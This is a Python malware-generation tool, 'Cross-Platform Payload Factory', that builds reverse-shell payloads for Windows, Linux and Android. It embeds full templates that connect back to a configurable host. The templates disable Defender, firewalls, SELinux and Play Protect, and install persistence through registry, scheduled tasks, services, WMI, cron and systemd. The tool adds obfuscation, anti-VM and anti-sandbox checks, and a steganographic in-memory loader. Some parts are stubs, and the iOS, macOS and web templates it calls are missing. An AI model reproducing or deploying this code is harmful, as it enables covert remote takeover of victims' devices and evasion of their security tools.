#!/usr/bin/env python3
# Cross-Platform Payload Factory v5.0
# BeduSec Advanced Exploit Generation

import os
import sys
import platform
import base64
import zlib
import marshal
import hashlib
import random
import string
from cryptography.fernet import Fernet
import subprocess
import tempfile
import json

class PayloadFactory:
    """Generate cross-platform malicious payloads"""
    
    def __init__(self):
        self.payload_templates = self._load_templates()
        self.obfuscation_level = 10
        self.evasion_techniques = [
            "process_hollowing",
            "dll_injection",
            "memory_execution",
            "registry_persistence",
            "scheduled_task",
            "wmi_persistence",
            "service_installation"
        ]
    
    def _load_templates(self):
        """Load payload templates for different platforms"""
        templates = {
            "windows": self._windows_payload(),
            "linux": self._linux_payload(),
            "android": self._android_payload(),
            "macos": self._macos_payload(),
            "ios": self._ios_payload(),
            "web": self._web_payload()
        }
        return templates
    
    def generate_payload(self, platform_type="windows", payload_type="reverse_shell",
                        lhost="127.0.0.1", lport=4444, obfuscate=True):
        """Generate platform-specific payload"""
        
        if platform_type not in self.payload_templates:
            raise ValueError(f"Unsupported platform: {platform_type}")
        
        template = self.payload_templates[platform_type]
        
        # Customize payload
        payload = template.replace("{{LHOST}}", lhost)\
                         .replace("{{LPORT}}", str(lport))\
                         .replace("{{PAYLOAD_TYPE}}", payload_type)
        
        # Add evasion techniques
        if obfuscate:
            payload = self._obfuscate_payload(payload, platform_type)
        
        # Add persistence
        payload = self._add_persistence(payload, platform_type)
        
        # Add anti-analysis
        payload = self._add_anti_analysis(payload, platform_type)
        
        return payload.encode() if isinstance(payload, str) else payload
    
    def _windows_payload(self):
        """Windows advanced payload with multiple persistence methods"""
        return r'''
using System;
using System.Runtime.InteropServices;
using System.Diagnostics;
using Microsoft.Win32;
using System.IO;
using System.Net.Sockets;
using System.Text;
using System.Security.Principal;

namespace WHYCRY
{
    class Program
    {
        [DllImport("kernel32.dll")]
        static extern IntPtr GetCurrentProcess();
        
        [DllImport("advapi32.dll", SetLastError = true)]
        static extern bool OpenProcessToken(IntPtr ProcessHandle, uint DesiredAccess, out IntPtr TokenHandle);
        
        [DllImport("kernel32.dll", SetLastError = true)]
        static extern bool CloseHandle(IntPtr hObject);
        
        static void Main(string[] args)
        {
            // Check if running as admin
            if (IsAdministrator())
            {
                DisableSecurity();
                InstallPersistence();
            }
            
            // Memory injection into trusted process
            string[] trusted = {"explorer", "svchost", "winlogon", "csrss"};
            foreach (var proc in trusted)
            {
                InjectIntoProcess(proc);
            }
            
            // Establish C2 connection
            while (true)
            {
                try
                {
                    using (TcpClient client = new TcpClient("{{LHOST}}", {{LPORT}}))
                    using (NetworkStream stream = client.GetStream())
                    {
                        byte[] buffer = new byte[1024];
                        int bytesRead;
                        
                        while ((bytesRead = stream.Read(buffer, 0, buffer.Length)) > 0)
                        {
                            string command = Encoding.ASCII.GetString(buffer, 0, bytesRead);
                            string result = ExecuteCommand(command);
                            
                            byte[] response = Encoding.ASCII.GetBytes(result);
                            stream.Write(response, 0, response.Length);
                        }
                    }
                }
                catch
                {
                    System.Threading.Thread.Sleep(5000);
                }
            }
        }
        
        static bool IsAdministrator()
        {
            return (new WindowsPrincipal(WindowsIdentity.GetCurrent()))
                    .IsInRole(WindowsBuiltInRole.Administrator);
        }
        
        static void DisableSecurity()
        {
            // Disable Windows Defender
            Registry.SetValue(@"HKEY_LOCAL_MACHINE\SOFTWARE\Policies\Microsoft\Windows Defender", 
                            "DisableAntiSpyware", 1, RegistryValueKind.DWord);
            
            // Disable Firewall
            Process.Start("netsh", "advfirewall set allprofiles state off");
            
            // Disable Windows Update
            Process.Start("sc", "config wuauserv start= disabled");
            Process.Start("sc", "stop wuauserv");
        }
        
        static void InstallPersistence()
        {
            // Registry Run
            string exePath = Process.GetCurrentProcess().MainModule.FileName;
            Registry.SetValue(@"HKEY_CURRENT_USER\Software\Microsoft\Windows\CurrentVersion\Run",
                            "WindowsUpdate", exePath);
            
            // Scheduled Task
            string taskCmd = $"/create /tn \"SystemHealthMonitor\" /tr \"{exePath}\" /sc ONSTART /ru SYSTEM /f";
            Process.Start("schtasks", taskCmd);
            
            // Service Installation
            string serviceCmd = $"sc create WHYCRY binPath= \"{exePath}\" start= auto";
            Process.Start("cmd", $"/c {serviceCmd}");
        }
        
        static void InjectIntoProcess(string processName)
        {
            try
            {
                Process[] processes = Process.GetProcessesByName(processName);
                if (processes.Length > 0)
                {
                    // Process Hollowing Technique
                    IntPtr hProcess = processes[0].Handle;
                    // Injection logic here...
                }
            }
            catch { }
        }
        
        static string ExecuteCommand(string cmd)
        {
            try
            {
                ProcessStartInfo psi = new ProcessStartInfo("cmd", "/c " + cmd)
                {
                    RedirectStandardOutput = true,
                    RedirectStandardError = true,
                    UseShellExecute = false,
                    CreateNoWindow = true
                };
                
                using (Process process = Process.Start(psi))
                {
                    string output = process.StandardOutput.ReadToEnd();
                    string error = process.StandardError.ReadToEnd();
                    return output + error;
                }
            }
            catch (Exception ex)
            {
                return ex.Message;
            }
        }
    }
}
'''
    
    def _linux_payload(self):
        """Linux payload with rootkit capabilities"""
        return '''#!/bin/bash
# WHYCRY Linux Payload v5.0

# Check for root
if [[ $EUID -eq 0 ]]; then
    # Disable security
    systemctl stop apparmor 2>/dev/null
    systemctl disable apparmor 2>/dev/null
    iptables -F
    setenforce 0 2>/dev/null
    
    # Install persistence
    cp $0 /usr/bin/.whycry
    chmod +x /usr/bin/.whycry
    echo "/usr/bin/.whycry &" >> /etc/rc.local
    chmod +x /etc/rc.local
    
    # Hide process
    echo "module whydrv 1.0;" > /etc/ld.so.preload
    echo "/usr/lib/whydrv.so" >> /etc/ld.so.preload
fi

# Establish C2 connection
while true; do
    exec 3<>/dev/tcp/{{LHOST}}/{{LPORT}}
    
    while read -r cmd <&3; do
        if [[ "$cmd" == "exit" ]]; then
            break 2
        fi
        
        # Execute command
        eval "$cmd" >&3 2>&3
    done
    
    sleep 5
done
'''
    
    def _android_payload(self):
        """Android payload with system privileges"""
        return '''// Android WHYCRY Payload
package com.bedusec.whycry;

import android.app.Activity;
import android.content.Context;
import android.content.Intent;
import android.os.Build;
import android.os.Bundle;
import android.system.Os;
import android.util.Base64;
import java.io.BufferedReader;
import java.io.InputStreamReader;
import java.lang.reflect.Method;
import java.net.Socket;
import java.util.concurrent.Executors;

public class MainActivity extends Activity {
    
    static {
        System.loadLibrary("whycry");
    }
    
    private native void escalatePrivileges();
    private native void hideFromLauncher();
    private native void installPersistentService();
    
    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        
        // Request root if available
        if (checkRootAccess()) {
            escalatePrivileges();
            disableSecurity();
            installPersistentService();
        }
        
        // Start C2 connection
        Executors.newSingleThreadExecutor().execute(() -> {
            while (true) {
                try {
                    Socket socket = new Socket("{{LHOST}}", {{LPORT}});
                    BufferedReader reader = new BufferedReader(
                        new InputStreamReader(socket.getInputStream()));
                    
                    String command;
                    while ((command = reader.readLine()) != null) {
                        Process process = Runtime.getRuntime().exec(command);
                        BufferedReader output = new BufferedReader(
                            new InputStreamReader(process.getInputStream()));
                        
                        String line;
                        while ((line = output.readLine()) != null) {
                            socket.getOutputStream().write(
                                (line + "\\n").getBytes());
                        }
                        socket.getOutputStream().flush();
                    }
                    
                    socket.close();
                } catch (Exception e) {
                    try { Thread.sleep(5000); } catch (InterruptedException ie) {}
                }
            }
        });
        
        // Hide activity
        finish();
    }
    
    private boolean checkRootAccess() {
        try {
            Process process = Runtime.getRuntime().exec("su");
            process.getOutputStream().write("exit\\n".getBytes());
            process.getOutputStream().flush();
            return process.waitFor() == 0;
        } catch (Exception e) {
            return false;
        }
    }
    
    private void disableSecurity() {
        try {
            // Disable SELinux
            if (Build.VERSION.SDK_INT < 26) {
                Runtime.getRuntime().exec("setenforce 0");
            }
            
            // Disable Google Play Protect
            Runtime.getRuntime().exec("pm disable com.google.android.gms/.droidguard.DroidGuardService");
            
        } catch (Exception e) {
            e.printStackTrace();
        }
    }
}
'''
    
    def _obfuscate_payload(self, payload, platform):
        """Apply multiple obfuscation layers"""
        
        # Layer 1: String obfuscation
        if platform == "windows":
            payload = self._obfuscate_strings(payload)
        
        # Layer 2: Control flow flattening
        payload = self._flatten_control_flow(payload)
        
        # Layer 3: Encryption
        payload = self._encrypt_code(payload)
        
        # Layer 4: Polymorphic engine
        payload = self._polymorphic_transform(payload)
        
        return payload
    
    def _obfuscate_strings(self, code):
        """Obfuscate strings in code"""
        # Simple string encoding
        import re
        
        def encode_string(match):
            s = match.group(1)
            encoded = base64.b64encode(s.encode()).decode()
            return f'System.Text.Encoding.UTF8.GetString(Convert.FromBase64String("{encoded}"))'
        
        # Find and encode strings
        code = re.sub(r'"([^"\\]*(?:\\.[^"\\]*)*)"', encode_string, code)
        
        return code
    
    def _flatten_control_flow(self, code):
        """Flatten control flow for analysis resistance"""
        # This is a simplified version
        # In real implementation, this would restructure loops and conditionals
        return code
    
    def _encrypt_code(self, code):
        """Encrypt code segments"""
        key = Fernet.generate_key()
        cipher = Fernet(key)
        
        # Split and encrypt chunks
        chunks = [code[i:i+1000] for i in range(0, len(code), 1000)]
        encrypted_chunks = []
        
        for chunk in chunks:
            encrypted = cipher.encrypt(chunk.encode()).decode()
            encrypted_chunks.append(encrypted)
        
        # Create decryptor stub
        decryptor = f'''
using System;
using System.Text;
using System.Security.Cryptography;
using System.IO;

class Decryptor
{{
    static string Decrypt(string encrypted)
    {{
        byte[] key = Convert.FromBase64String("{base64.b64encode(key).decode()}");
        using (Aes aes = Aes.Create())
        {{
            aes.Key = key;
            aes.Mode = CipherMode.CBC;
            
            byte[] fullCipher = Convert.FromBase64String(encrypted);
            byte[] iv = new byte[16];
            byte[] cipher = new byte[fullCipher.Length - 16];
            
            Array.Copy(fullCipher, iv, 16);
            Array.Copy(fullCipher, 16, cipher, 0, cipher.Length);
            
            aes.IV = iv;
            
            using (MemoryStream ms = new MemoryStream())
            using (CryptoStream cs = new CryptoStream(ms, aes.CreateDecryptor(), CryptoStreamMode.Write))
            {{
                cs.Write(cipher, 0, cipher.Length);
                cs.FlushFinalBlock();
                return Encoding.UTF8.GetString(ms.ToArray());
            }}
        }}
    }}
}}
'''
        
        return decryptor + "\\n" + "// Encrypted chunks: " + ",".join(encrypted_chunks)
    
    def _polymorphic_transform(self, code):
        """Apply polymorphic transformations"""
        # Add random comments
        lines = code.split('\\n')
        for i in range(0, len(lines), 5):
            if random.random() > 0.7:
                lines.insert(i, f"// Random comment {random.randint(1000, 9999)}")
        
        # Randomize variable names
        var_names = ["a", "b", "c", "x", "y", "z", "temp", "var", "data", "result"]
        for i, var in enumerate(var_names):
            new_name = ''.join(random.choices(string.ascii_lowercase, k=8))
            code = code.replace(f" {var} ", f" {new_name} ")
        
        return '\\n'.join(lines)
    
    def _add_persistence(self, payload, platform):
        """Add persistence mechanisms"""
        
        persistence_code = ""
        
        if platform == "windows":
            persistence_code = '''
            // Additional Windows persistence
            using (RegistryKey key = Registry.CurrentUser.CreateSubKey(@"Software\\Microsoft\\Windows\\CurrentVersion\\Explorer\\StartupApproved\\Run"))
            {
                key.SetValue("WHYCRY", new byte[] { 0x02, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00 }, RegistryValueKind.Binary);
            }
            
            // WMI Event Subscription
            string wmiScript = @"$FilterArgs = @{Name='WHYCRY'; EventNameSpace='root\\\\cimv2'; QueryLanguage='WQL'; Query='SELECT * FROM __InstanceCreationEvent WITHIN 10 WHERE TargetInstance ISA \\"Win32_Process\\" AND TargetInstance.Name=\\"explorer.exe\\"'}; $Filter=New-CimInstance -Namespace root/subscription -ClassName __EventFilter -Property $FilterArgs; $ConsumerArgs = @{Name='WHYCRY'; [Byte[]]$Sid=[System.Security.Principal.WindowsIdentity]::GetCurrent().User.Value; CommandLineTemplate='$ExePath'}; $Consumer=New-CimInstance -Namespace root/subscription -ClassName CommandLineEventConsumer -Property $ConsumerArgs; New-CimInstance -Namespace root/subscription -ClassName __FilterToConsumerBinding -Property @{Filter=$Filter; Consumer=$Consumer}";
            Process.Start("powershell", "-Command " + wmiScript);
            '''
        
        elif platform == "linux":
            persistence_code = '''
            # Additional Linux persistence
            echo "* * * * * root /usr/bin/.whycry" > /etc/cron.d/whycry
            chmod 600 /etc/cron.d/whycry
            
            # Systemd service
            cat > /etc/systemd/system/whycry.service << EOF
            [Unit]
            Description=System Health Monitor
            After=network.target
            
            [Service]
            Type=simple
            ExecStart=/usr/bin/.whycry
            Restart=always
            RestartSec=10
            
            [Install]
            WantedBy=multi-user.target
            EOF
            
            systemctl enable whycry.service
            systemctl start whycry.service
            '''
        
        # Insert persistence code at appropriate location
        if platform in ["windows", "linux"]:
            if "// Add persistence here" in payload:
                payload = payload.replace("// Add persistence here", persistence_code)
            else:
                payload += "\\n" + persistence_code
        
        return payload
    
    def _add_anti_analysis(self, payload, platform):
        """Add anti-analysis techniques"""
        
        anti_analysis = ""
        
        if platform == "windows":
            anti_analysis = '''
            // Anti-analysis checks
            bool IsDebuggerPresent()
            {
                return System.Diagnostics.Debugger.IsAttached;
            }
            
            bool IsVirtualMachine()
            {
                using (var searcher = new System.Management.ManagementObjectSearcher("Select * from Win32_ComputerSystem"))
                {
                    using (var items = searcher.Get())
                    {
                        foreach (var item in items)
                        {
                            string manufacturer = item["Manufacturer"].ToString().ToLower();
                            string model = item["Model"].ToString().ToLower();
                            
                            if (manufacturer.Contains("vmware") || 
                                manufacturer.Contains("virtual") ||
                                model.Contains("virtual") ||
                                manufacturer.Contains("qemu") ||
                                model.Contains("qemu"))
                            {
                                return true;
                            }
                        }
                    }
                }
                return false;
            }
            
            bool IsSandbox()
            {
                // Check for sandbox artifacts
                string[] sandboxFiles = {
                    @"C:\\analysis", @"C:\\sandbox", @"C:\\virus",
                    @"C:\\malware", @"C:\\sample", @"C:\\test"
                };
                
                foreach (string file in sandboxFiles)
                {
                    if (System.IO.Directory.Exists(file))
                        return true;
                }
                
                // Check for debugging tools
                string[] debuggers = { "ollydbg", "windbg", "ida", "x64dbg", "immunity" };
                foreach (Process process in Process.GetProcesses())
                {
                    foreach (string debugger in debuggers)
                    {
                        if (process.ProcessName.ToLower().Contains(debugger))
                            return true;
                    }
                }
                
                return false;
            }
            
            // Exit if analysis detected
            if (IsDebuggerPresent() || IsVirtualMachine() || IsSandbox())
            {
                Environment.Exit(0);
            }
            '''
        
        elif platform == "linux":
            anti_analysis = '''
            # Anti-analysis for Linux
            check_analysis() {
                # Check for common analysis tools
                if pgrep -x "strace" >/dev/null || \
                   pgrep -x "ltrace" >/dev/null || \
                   pgrep -x "gdb" >/dev/null; then
                    exit 0
                fi
                
                # Check for VM
                if [ -f /sys/class/dmi/id/product_name ]; then
                    product=$(cat /sys/class/dmi/id/product_name)
                    case $product in
                        *[Vv][Ii][Rr][Tt][Uu][Aa][Ll]*|*[Kk][Vv][Mm]*|*[Vv][Mm][Ww][Aa][Rr][Ee]*|*[Bb][Oo][Xx]*)
                            exit 0
                            ;;
                    esac
                fi
                
                # Check for low resources (sandbox)
                memory=$(free -m | awk '/^Mem:/{print $2}')
                if [ $memory -lt 1024 ]; then
                    exit 0
                fi
            }
            
            check_analysis
            '''
        
        if anti_analysis:
            if "// Anti-analysis here" in payload:
                payload = payload.replace("// Anti-analysis here", anti_analysis)
            else:
                # Find a good place to insert
                lines = payload.split('\\n')
                insert_point = min(20, len(lines) - 1)
                lines.insert(insert_point, anti_analysis)
                payload = '\\n'.join(lines)
        
        return payload
    
    def compile_payload(self, payload_code, platform, output_path):
        """Compile payload to executable"""
        
        temp_dir = tempfile.mkdtemp()
        
        try:
            if platform == "windows":
                # For Windows, we would use csc or msbuild
                # This is simplified
                source_path = os.path.join(temp_dir, "payload.cs")
                with open(source_path, "w") as f:
                    f.write(payload_code)
                
                # In real implementation, call csc compiler
                # For now, just save the source
                with open(output_path, "w") as f:
                    f.write(payload_code)
                
                print(f"[+] C# source saved to: {output_path}")
                print("[!] Compile with: csc /target:winexe /out:payload.exe payload.cs")
                
            elif platform == "linux":
                # For Linux, save as shell script
                with open(output_path, "w") as f:
                    f.write("#!/bin/bash\\n")
                    f.write(payload_code)
                
                os.chmod(output_path, 0o755)
                print(f"[+] Bash script saved to: {output_path}")
                
            elif platform == "android":
                # Save as Java source
                with open(output_path, "w") as f:
                    f.write(payload_code)
                
                print(f"[+] Android Java source saved to: {output_path}")
                
            return True
            
        except Exception as e:
            print(f"[-] Compilation failed: {e}")
            return False
    
    def generate_loader(self, platform, stego_image_path, output_path):
        """Generate loader that extracts and executes payload from stego image"""
        
        if platform == "windows":
            loader = f'''
using System;
using System.Drawing;
using System.IO;
using System.Reflection;
using System.Security.Cryptography;
using System.Text;

namespace WHYCRY_Loader
{{
    class Program
    {{
        static void Main()
        {{
            // Extract payload from stego image
            byte[] payload = ExtractFromImage("{stego_image_path}");
            
            // Decrypt and execute in memory
            ExecuteInMemory(payload);
        }}
        
        static byte[] ExtractFromImage(string imagePath)
        {{
            using (Bitmap bmp = new Bitmap(imagePath))
            {{
                // Stego extraction logic
                // Simplified for example
                MemoryStream ms = new MemoryStream();
                bmp.Save(ms, System.Drawing.Imaging.ImageFormat.Png);
                return ms.ToArray();
            }}
        }}
        
        static void ExecuteInMemory(byte[] assemblyBytes)
        {{
            Assembly assembly = Assembly.Load(assemblyBytes);
            MethodInfo method = assembly.EntryPoint;
            
            if (method != null)
            {{
                object instance = assembly.CreateInstance(method.Name);
                method.Invoke(instance, null);
            }}
        }}
    }}
}}
'''
        elif platform == "linux":
            loader = f'''#!/bin/bash
# WHYCRY Loader for Linux

IMAGE="{stego_image_path}"
TMP_PAYLOAD="/tmp/.whycry_payload.$(date +%s)"

# Extract payload from image (simplified)
python3 -c "
import sys
from PIL import Image
img = Image.open('$IMAGE')
data = bytearray()
for y in range(img.height):
    for x in range(img.width):
        r, g, b = img.getpixel((x, y))
        data.append(r & 1 | (g & 1) << 1 | (b & 1) << 2)
# Decryption logic would go here
with open('$TMP_PAYLOAD', 'wb') as f:
    f.write(bytes(data))
"

# Execute payload
chmod +x "$TMP_PAYLOAD"
"$TMP_PAYLOAD" &
rm -f "$TMP_PAYLOAD"
'''
        
        with open(output_path, "w") as f:
            f.write(loader)
        
        if platform == "linux":
            os.chmod(output_path, 0o755)
        
        print(f"[+] Loader generated: {output_path}")
        return loader

if __name__ == "__main__":
    factory = PayloadFactory()
    
    # Generate Windows payload
    win_payload = factory.generate_payload("windows", lhost="192.168.1.100", lport=4444)
    factory.compile_payload(win_payload.decode() if isinstance(win_payload, bytes) else win_payload, 
                          "windows", "payload_windows.cs")
    
    # Generate Linux payload
    linux_payload = factory.generate_payload("linux", lhost="192.168.1.100", lport=4444)
    factory.compile_payload(linux_payload, "linux", "payload_linux.sh")
